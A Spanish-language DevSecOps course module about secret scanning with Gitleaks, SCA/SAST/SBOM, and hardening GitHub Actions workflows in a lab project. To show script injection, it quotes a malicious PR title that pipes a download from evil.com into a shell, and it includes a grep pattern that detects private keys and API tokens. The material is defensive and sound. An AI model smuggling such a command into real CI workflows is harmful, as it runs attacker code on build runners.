# Módulo 4: DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro

> **De dónde venimos:** En el [Módulo 3: Artefactos y Contenedores](/curso/cicd/3) dejaste listo en `~/labs/cicd/aurora-ci`: *Script de empaquetado con checksum SHA-256 y workflow de publicación*. Seguimos trabajando dentro de **la misma carpeta `~/labs/cicd/aurora-ci`** de **Pipeline Tienda Aurora (aurora-ci)** (sin borrar nada ni empezar de cero) para dar el siguiente paso: **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro**.

## Aprende construyendo

### Tema 1: Secret Scanning (Gitleaks) y Push Protection antes de llegar al historial · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos
Al terminar este tema sabrás:
- ejecutar gitleaks en cada pr sobre el rango de commits del pr: Rápido (<15 s) y sin falsos positivos de historial viejo
- activar github secret scanning + push protection en la configuración del repo: Segunda capa del lado servidor
- añadir un chequeo rápido local de secretos en `scripts/check_secretos.sh`: Verificable desde tu portátil

> **Antes de empezar:** Una vez que una clave privada entra en un commit público, bots automatizados la prueban en menos de 60 segundos.

> **Problema real:** Un token temporal de prueba se cuela en un PR y nadie lo detecta en la revisión humana.

> **Modelo mental:** Activar **Push Protection** en GitHub + **Gitleaks** en CI bloquea credenciales ANTES de que toquen `main`.

#### Cómo funciona

```mermaid
flowchart LR
  Commit["PR con posible token"] --> GL["Gitleaks / Secret Scanning"] -->|"Detecta secreto"| Block["PR bloqueado al instante"]
```

1. **Ejecutar Gitleaks en cada PR sobre el rango de commits del PR:** Rápido (<15 s) y sin falsos positivos de historial viejo.
2. **Activar GitHub Secret Scanning + Push Protection en la configuración del repo:** Segunda capa del lado servidor.
3. **Añadir un chequeo rápido local de secretos en `scripts/check_secretos.sh`:** Verificable desde tu portátil.

#### Glosario del tema
- **Secret Scanning:** Análisis automático de patrones y entropía para detectar claves API, tokens y llaves privadas en código.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

> **Origen del ejemplo:** Proyecto **Pipeline Tienda Aurora (aurora-ci)** · Carpeta única `~/labs/cicd/aurora-ci` · Archivo que creas o editas ahora: `scripts/check_secretos.sh` · Qué tienes listo antes de este paso: que creas ahora en `~/labs/cicd/aurora-ci`: `scripts/puerta_calidad.sh` · Comando para probarlo: `bash scripts/check_secretos.sh`.

Asegúrate de estar dentro de `~/labs/cicd/aurora-ci` y crea o actualiza `scripts/check_secretos.sh`:

```bash
#!/usr/bin/env bash
set -euo pipefail
if grep -rnE "BEGIN (RSA|OPENSSH) PRIVATE KEY|AKIA[0-9A-Z]{16}|sk_live_" app/ .github/ 2>/dev/null; then
  echo "ALERTA: posible secreto detectado" >&2
  exit 1
fi
echo "Escaneo de secretos: 0 hallazgos"
```

Ejecuta en tu terminal dentro de `~/labs/cicd/aurora-ci`:

```bash
bash scripts/check_secretos.sh
```

Este chequeo rápido corre en milisegundos y sirve de base antes de añadir Gitleaks completo en GitHub Actions.

> **Salida esperada:**
> ```text
> Escaneo de secretos: 0 hallazgos
> ```

> **Trampa común:** Dejar credenciales de prueba reales en archivos `.test.mjs` pensando que los tests no importan.

> **Si algo falla:**
> - **Regla:** En tests usa siempre cadenas ficticias evidentes (`"token-ficticio-test"`).

> **Dudas frecuentes:**
> - *¿Qué hacer si Gitleaks detecta un secreto que SÍ era real?* Rótalo inmediatamente en el proveedor antes de limpiar el commit.

#### Ejercicio verificable 1
¿Por qué debe activarse tanto el escaneo en CI (Gitleaks) como Push Protection en el servidor Git?

**Respuesta esperada:** Porque Push Protection frena el secreto antes siquiera de subirlo al repositorio remoto, y CI añade una capa adicional personalizable

</details>

### Tema 2: SCA (dependencias), SAST (código) y generación de SBOM · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos
Al terminar este tema sabrás:
- bloquear prs solo ante severidades `high`/`critical` con parche disponible: Evita bloquear entregas por avisos informativos sin solución
- generar un sbom cyclonedx o spdx junto a cada release: Permite responder auditorías Zero-Day en minutos
- automatizar prs de actualización con renovate o dependabot: Mantiene deuda de parches controlada

> **Antes de empezar:** El 80 % de una aplicación moderna son dependencias de terceros. Necesitas vigilar tanto tus propias líneas (SAST) como tus librerías (SCA).

> **Problema real:** Una librería transitiva recibe un CVE crítico (tipo Log4Shell) y nadie sabe qué servicios la usan.

> **Modelo mental:** **SCA** (Trivy / `npm audit` / Dependabot) vigila CVEs en dependencias; **SAST** (CodeQL / Semgrep) detecta SQLi, XSS o deserialización insegura en tu código; **SBOM** genera el inventario exacto de cada build.

#### Cómo funciona

```mermaid
flowchart LR
  Code["Tu código"] --> SAST["SAST (CodeQL / Semgrep)"]
  Deps["Lockfile / Imagen"] --> SCA["SCA (Trivy / Dependabot) + SBOM"]
```

1. **Bloquear PRs solo ante severidades `HIGH`/`CRITICAL` con parche disponible:** Evita bloquear entregas por avisos informativos sin solución.
2. **Generar un SBOM CycloneDX o SPDX junto a cada release:** Permite responder auditorías Zero-Day en minutos.
3. **Automatizar PRs de actualización con Renovate o Dependabot:** Mantiene deuda de parches controlada.

#### Glosario del tema
- **SCA (Software Composition Analysis):** Análisis de dependencias de código abierto para detectar vulnerabilidades CVE y licencias incompatibles.
- **SAST:** Análisis estático del código fuente para localizar patrones de vulnerabilidades sin ejecutar la aplicación.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

> **Origen del ejemplo:** Proyecto **Pipeline Tienda Aurora (aurora-ci)** · Carpeta única `~/labs/cicd/aurora-ci` · Archivo que creas o editas ahora: `docs/sast-sca-sbom.md` · Qué tienes listo antes de este paso: que creas ahora en `~/labs/cicd/aurora-ci`: `scripts/check_secretos.sh` · Comando para probarlo: `test -f docs/sast-sca-sbom.md && echo "Triada DevSecOps documentada"`.

Asegúrate de estar dentro de `~/labs/cicd/aurora-ci` y crea o actualiza `docs/sast-sca-sbom.md`:

```markdown
# Triada DevSecOps en CI
- **SCA:** Trivy / `npm audit` + Dependabot/Renovate.
- **SAST:** GitHub CodeQL o Semgrep en PRs.
- **SBOM:** `syft` o `trivy image --format cyclonedx` adjunto al release.
```

Ejecuta en tu terminal dentro de `~/labs/cicd/aurora-ci`:

```bash
test -f docs/sast-sca-sbom.md && echo "Triada DevSecOps documentada"
```

Automatizar SCA + SAST + SBOM convierte la seguridad en parte natural del flujo de entrega.

> **Salida esperada:**
> ```text
> Triada DevSecOps documentada
> ```

> **Trampa común:** Activar un escáner con 500 reglas ruidosas bloqueando PRs desde el día uno: el equipo buscará cómo desactivarlo. Empieza con reglas `HIGH`/`CRITICAL` confiables.

> **Si algo falla:**
> - **Nota:** En GitHub repos públicos CodeQL es gratuito y se integra directo en la pestaña *Security > Code scanning*.

> **Dudas frecuentes:**
> - *¿Qué es DAST?* Pruebas dinámicas de seguridad (como OWASP ZAP) atacando la aplicación ya levantada en staging.

#### Ejercicio verificable 2
¿Qué diferencia clave existe entre un análisis SAST y un análisis SCA en un pipeline DevSecOps?

**Respuesta esperada:** SAST analiza tu propio código fuente buscando fallos de seguridad, mientras SCA audita tus dependencias y librerías de terceros buscando CVEs conocidos

</details>

### Tema 3: Endurecer tus propios workflows CI (inyección de scripts y pinning por SHA) · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos
Al terminar este tema sabrás:
- usar siempre `env:` al pasar textos de prs, issues o nombres de rama a scripts `run:`: Neutraliza la inyección de comandos en CI
- fijar actions externas por sha (`uses: org/action@<sha> # v2`): Inmune a secuestro de tags
- revisar la seguridad de tus yaml con `actionlint` o `zizmor`: Linters especializados para GitHub Actions

> **Antes de empezar:** El propio pipeline de CI es un objetivo valioso para atacantes porque tiene acceso a publicar paquetes y desplegar a producción.

> **Problema real:** Interpolar `${{ github.event.pull_request.title }}` directo dentro de un `run:` permite ejecutar comandos arbitrarios en el runner si un atacante abre un PR con título malicioso (`"; curl evil.com | sh #`).

> **Modelo mental:** Dos reglas de hierro para blindar workflows: 1) pasa cualquier dato no confiable de GitHub mediante `env:` (nunca directo en `${{ ... }}` dentro de `run:`), y 2) fija Actions de terceros por su **commit SHA de 40 caracteres**.

#### Cómo funciona

```mermaid
flowchart LR
  Bad["run: echo ${{ github.event.issue.title }} (INYECCIÓN!)"] -.-> Good["env: TITLE: ${{ ... }} -> run: echo \"$TITLE\" (SEGURO)"]
```

1. **Usar siempre `env:` al pasar textos de PRs, issues o nombres de rama a scripts `run:`:** Neutraliza la inyección de comandos en CI.
2. **Fijar Actions externas por SHA (`uses: org/action@<sha> # v2`):** Inmune a secuestro de tags.
3. **Revisar la seguridad de tus YAML con `actionlint` o `zizmor`:** Linters especializados para GitHub Actions.

#### Glosario del tema
- **Script Injection en CI:** Vulnerabilidad que permite ejecutar comandos shell arbitrarios en el runner al interpolar entradas externas de GitHub directo en `run:`.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

> **Origen del ejemplo:** Proyecto **Pipeline Tienda Aurora (aurora-ci)** · Carpeta única `~/labs/cicd/aurora-ci` · Archivo que creas o editas ahora: `docs/hardening-workflows.md` · Qué tienes listo antes de este paso: que creas ahora en `~/labs/cicd/aurora-ci`: `docs/sast-sca-sbom.md` · Comando para probarlo: `test -f docs/hardening-workflows.md && echo "Hardening workflows listo"`.

Asegúrate de estar dentro de `~/labs/cicd/aurora-ci` y crea o actualiza `docs/hardening-workflows.md`:

```markdown
# Hardening de GitHub Actions
1. `permissions: contents: read` a nivel raíz del workflow.
2. Nunca interpolar `github.event.pull_request.title` ni `head_ref` directo en `run:`; usar `env:`.
3. Fijar acciones externas por commit SHA completo.
4. Evitar `pull_request_target` ejecutando código del fork.
```

Ejecuta en tu terminal dentro de `~/labs/cicd/aurora-ci`:

```bash
test -f docs/hardening-workflows.md && echo "Hardening workflows listo"
```

Estas 4 reglas cubren los ataques reales más frecuentes contra pipelines CI/CD modernos.

> **Salida esperada:**
> ```text
> Hardening workflows listo
> ```

> **Trampa común:** Asumir que un título de PR o nombre de rama es texto inofensivo dentro de un bloque `run:`.

> **Si algo falla:**
> - **Herramienta recomendada:** `zizmor` audita tus `.github/workflows/*.yml` detectando inyecciones, permisos excesivos y `pull_request_target` inseguros.

> **Dudas frecuentes:**
> - *¿Las acciones oficiales `actions/checkout` también pueden pinearse por SHA?* Sí, y Renovate/Dependabot actualizan el SHA automáticamente manteniendo el comentario `# v4`.

#### Ejercicio verificable 3
¿Por qué debes pasar `${{ github.event.pull_request.title }}` a través de una variable `env:` en lugar de escribirlo directamente dentro de un comando `run:`?

**Respuesta esperada:** Para evitar vulnerabilidades de inyección de comandos shell si el título del PR contiene comillas o metacaracteres maliciosos

</details>

> **Hacia dónde vamos:** Ya tienes listo *Checklist y escaneo automatizado de seguridad integrado en aurora-ci* dentro de `~/labs/cicd/aurora-ci`. En el [Módulo 5: Entornos y OIDC](/curso/cicd/5) continuaremos sobre estos mismos archivos para avanzar a **Entornos protegidos, aprobaciones y autenticación OIDC sin llaves estáticas**.
